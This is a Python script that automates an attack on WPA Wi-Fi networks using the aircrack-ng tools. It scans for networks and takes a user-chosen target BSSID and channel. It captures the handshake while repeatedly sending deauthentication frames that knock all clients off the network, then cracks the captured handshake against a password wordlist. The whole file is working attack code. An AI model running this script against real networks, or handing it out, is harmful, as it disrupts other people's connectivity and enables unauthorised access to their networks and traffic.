import subprocess 
import time
import signal
import os
import threading

interface = "wlan0"
monitor_interface = interface + "mon"

def scan_networks():
    print("[*] Scanning networks... (Press Ctrl+C to stop)")
    try:
        subprocess.run(["airodump-ng", monitor_interface])
    except KeyboardInterrupt:
        pass

def deauth_attack(bssid):
    print("[*] Sending deauth to all clients...")
    subprocess.run([
        "aireplay-ng", "--deauth", "10",
        "-a", bssid,
        monitor_interface
    ])

def continuous_deauth(bssid, stop_event):
    while not stop_event.is_set():
        deauth_attack(bssid)
        time.sleep(5)  # Deauth every 5 seconds

def capture_handshake(bssid, channel, output_file, duration=90):
    print(f"[*] Starting handshake capture for {duration} seconds...")
    proc = subprocess.Popen([
        "airodump-ng",
        "-c", channel,
        "--bssid", bssid,
        "-w", output_file,
        monitor_interface
    ])
    stop_event = threading.Event()
    deauth_thread = threading.Thread(target=continuous_deauth, args=(bssid, stop_event))
    deauth_thread.start()
    try:
        time.sleep(duration)
        stop_event.set()
        deauth_thread.join()
        proc.send_signal(signal.SIGINT)  # Gracefully stop
        proc.wait()
        print("[*] Capture stopped.")
    except KeyboardInterrupt:
        stop_event.set()
        deauth_thread.join()
        proc.terminate()

def crack_handshake(output_file, wordlist, bssid):
    cap_file = output_file + "-01.cap"
    print(f"[*] Cracking {cap_file}...")
    subprocess.run([
        "aircrack-ng",
        "-w", wordlist,
        "-b", bssid,
        cap_file
    ])

# --- Main Execution ---
scan_networks()

print("\nAfter scanning, enter the target info:")
bssid = input("Enter BSSID of target network: ").strip()
channel = input("Enter channel of target network: ").strip()
output_file = "handshake_capture"

# Start capture and continuous deauth
capture_handshake(bssid, channel, output_file)

# Crack
wordlist = input("Enter path to wordlist (e.g., /usr/share/wordlists/rockyou.txt): ").strip()
crack_handshake(output_file, wordlist, bssid)
